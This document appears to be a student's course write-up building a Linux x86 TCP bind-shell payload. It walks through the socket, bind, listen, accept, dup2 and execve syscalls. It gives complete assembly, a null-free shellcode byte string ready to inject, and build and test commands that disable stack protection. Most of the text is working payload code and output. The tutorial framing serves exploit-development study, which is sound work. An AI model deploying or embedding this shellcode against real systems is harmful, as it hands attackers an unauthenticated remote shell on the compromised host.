# Assignment #1: Bind Shell
## Assignment
* Create a Shell_Bind_TCP shellcode
  * Binds to a port
  * Execs Shell on incoming connection
* Port number should be	easily configurable  

## Strategy
The analyzing of the shell_bind_tcp shellcode in the couse shows the general architecture of the expected shellcode:
1. Setting up a Socket with sycall 102
   1. Setting up the socket itself  with syscall 102 and first parameter 1 (SYS_SOCKET)
   2. Bind to a TCP port with syscall 102 und first parameter 2 (SYS_BIND)
   3. Listen on this TCP socket with syscall 102 and first parameter 4 (SYS_LISTEN)
   4. Waiting for incoming connections and accepting these with syscall 102 and first parameter 5 (SYS_ACCEPT)
2. Duplicating the file descriptors to the new socket connection with the dup2 syscall
3. Execve a /bin/sh

## Solution

As first part, we have to create the tcp socket using socketcall (syscall 102). The man page shows us the syntax:
![socketcall man page](images/01_bindshell/01_01_man_socketcall.png)
We for all the following socket steps, we have to use the same syscall caocketcall but different socketcall functions. The arguments for the different functions have to be pushed to the stack.

Lets start with creating the tcp "base" socket using socket function=1 for SYS_SOCKET. Here too the man page gives us the necessary information:

```
SOCKET(2)                            Linux Programmer's Manual                           SOCKET(2)

NAME
       socket - create an endpoint for communication

SYNOPSIS
       #include <sys/types.h>          /* See NOTES */
       #include <sys/socket.h>

       int socket(int domain, int type, int protocol);

DESCRIPTION
       socket() creates an endpoint for communication and returns a descriptor.

```
So we apply the SYS_SOCKET "subcall" with the following parameters:
* protocol=0 for IPPROTO_IP
* type=1 for SOCK_STREAM
* domain=2 for AF_INET

```asm
	;SOCKETCALL (for SOCKET)
	xor eax,eax
	mov al, 102 	;syscall=102 for socketcall
	xor ebx,ebx
	mov bl, 1	;socket function=1 for SYS_SOCKET

	;SYS_SOCKET arguments (in reverse order for stack)
	;int socket(int domain, int type, int protocol);
	xor edx,edx
	push edx	;protocol=0 for IPPROTO_IP
	push ebx	;type=1 for SOCK_STREAM
	push byte 0x02	;domain=2 for AF_INET
	mov ecx,esp	;Pointer to arguments on stack in ecx
	int 0x80	;Run syscall 102
	
	mov esi, eax	;save socket file descriptor
```
Next step is binding this socket to a tcp port. The man page shows us the relevant information for this subcall:

```
int bind(int sockfd, const struct sockaddr *addr,socklen_t addrlen);
```

A sockaddr struct has wo be composed. We use the following information:
* 0 for acces from any address
* 4444 for Binding Port - this is marked to be changeable
* 2 for AF_INET

So the pointer to this struct can be pushed on stack and is part of the bind subcall:

```asm
	;SOCKETCALL (for SYS_BIND)
	xor eax,eax	
	mov al, 102	;syscall=102 for socketcall
	inc ebx		;socket function=2 for SYS_BIND

	;SYS_BIND arguments (in reverse order for stack)
	;int bind(int sockfd, const struct sockaddr *addr, socklen_t addrlen);
	
	;Building sockaddr struct:
	push edx	;0 for from address (any)
	;##########CHANGEME##################################################CHANGEME###
	push word 0x5C11	;4444 for Binding Port in (REVERSE) Hex
	;##########CHANGEME##################################################ChANGEME###
	push word 0x02	;2 for AF_INET
	mov ecx,esp	;Pointer to sockaddr struct, comes on stack also

	;Main arguments for SYS_BIND (rev order)
	push 16		;16 for addrlen
	push ecx	;Pointer to sockaddr struct
	push esi	;sockfd
	mov ecx,esp	;Poitner to arguments
	int 0x80	;run syscall
```

Next step is to bring the Socket to the listen state, with the subcall 4 ("SYS_LISTEN"):

```asm
	;SOCKETCALL (for SYS_LISTEN)
	xor eax,eax
	mov al,102	;syscall=102 for socketcall
	xor ebx,ebx
	mov bl,4	;socket function=4 for SYS_LISTEN

	;SYS_LISTEN Arguments (rev order)
	;int listen(int sockfd, int backlog);
	push edx	;0 for backlog
	push esi	;sockfd
	mov ecx,esp	;Pointer to arguments
	int 0x80	;run syscall
```

And finally our socket has to accept the incoming connections:

```asm
	;SOCKETCALL (for SYS_ACCEPT)
	xor eax,eax
	mov al,102	;syscall=102 for socketcall
	xor ebx,ebx
	mov bl,5	;socket function=5 for SYS_ACCEPT

	;SYS_ACCEPT Arguments (rev order)
	;int accept(int sockfd, struct sockaddr *addr, socklen_t *addrlen);
	push edx	;0 -- nothing needed
	push edx	;0 -- nothign needed
	push esi	;sockfd
	mov ecx,esp	;Pointer to args
	int 0x80	;run syscall

	mov esi,eax	;got new sockfd =)=)=)
```

This is the point, where we have a working socket connection and an new file descriptor for this connection. We have to use the dup2 syscall (63) to let stdin, stdout and stderr point to this new sockfs. This is done in the following loop:

```asm
	;### DUP2 Part ###
	;int dup2(int oldfd, int newfd);i
	;for {stdin,stdout,stderr}=newfd: oldfd=sockfd
	mov ebx,esi	;sockfd as oldfd
	xor ecx,ecx
	mov cl,2	;start with stderr (and count down in a loop)
dup2loop:
	xor eax,eax
	mov al,63	;syscall=63 for dup2
	int 0x80	;run syscall (with loopcounter as newfd)
	dec ecx
	jns dup2loop		;2...0 in loop
```

As final part of this shellcode, we use execve (syscall 11) to spawn a /bin/sh. Therefore the String "/bin//sh" is pushed onto the stack and the syscall is invoked:

```asm
	;### EXECVE Part ####
	;execve (11) to spawn /bin/sh
	xor eax,eax
	mov al,11 ;syscall=11 for execve
	xor ecx,ecx ;no argv (works!)
	xor edx,edx ;no envp
	push edx ;nullbyte(word)
	push 0x68732f2f ;/bin//sh
	push 0x6e69622f ;(reverse)
	mov ebx, esp ;position of string on stack
	int 0x80 ;run syscall

```

The complete shellcode is available in the repository.
## Test
We build the executable with nasm and ld:
```
sebi@slae:~/01_bindshell$ nasm -f elf32 -o 01_bindshell.o 01_bindshell.asm 
sebi@slae:~/01_bindshell$ ld -o 01_bindshell 01_bindshell.o
```
This executable can be now be run to spawn the bind shell:

![netcat proof](images/01_bindshell/netcat.png)

But for a real useable shellcode we have to check if it has no nullbytes and can be injected in another programm. We use objdump for checking the bytes (only a part of the output:

![objdump nullbyte check](images/01_bindshell/objdump.png)

And with the following command wie create the copyable byte representation:
```
sebi@slae:~/01_bindshell$ objdump -d 01_bindshell | grep '[0-9a-f]:'|grep -v 'file'|cut -f2 -d:|cut -f1-8 -d' '|tr -s ' '|tr '\t' ' '|sed 's/ $//g'|sed 's/ /\\x/g'|paste -d '' -s |sed 's/^/"/'|sed 's/$/"/g'
"\x31\xc0\xb0\x66\x31\xdb\xb3\x01\x31\xd2\x52\x53\x6a\x02\x89\xe1\xcd\x80\x89\xc6\x31\xc0\xb0\x66\x43\x52\x66\x68\x11\x5c\x66\x6a\x02\x89\xe1\x6a\x10\x51\x56\x89\xe1\xcd\x80\x31\xc0\xb0\x66\x31\xdb\xb3\x04\x52\x56\x89\xe1\xcd\x80\x31\xc0\xb0\x66\x31\xdb\xb3\x05\x52\x52\x56\x89\xe1\xcd\x80\x89\xc6\x89\xf3\x31\xc9\xb1\x02\x31\xc0\xb0\x3f\xcd\x80\x49\x79\xf7\x31\xc0\xb0\x0b\x31\xc9\x31\xd2\x52\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\xcd\x80"
sebi@slae:~/01_bindshell$ 
```
This byte representation will be used in sctest.c to run the shellcode after compiling:

```
sebi@slae:~/01_bindshell$ gcc -fno-stack-protector -z execstack sctest.c -o shellcode
```

Execute it and connect with netcat:
![netcat proof](images/01_bindshell/sctest.png)

It works like expected :).

All files can be found in the [repository](https://github.com/blauerbatzen/SLAE/tree/master/01_bindshell).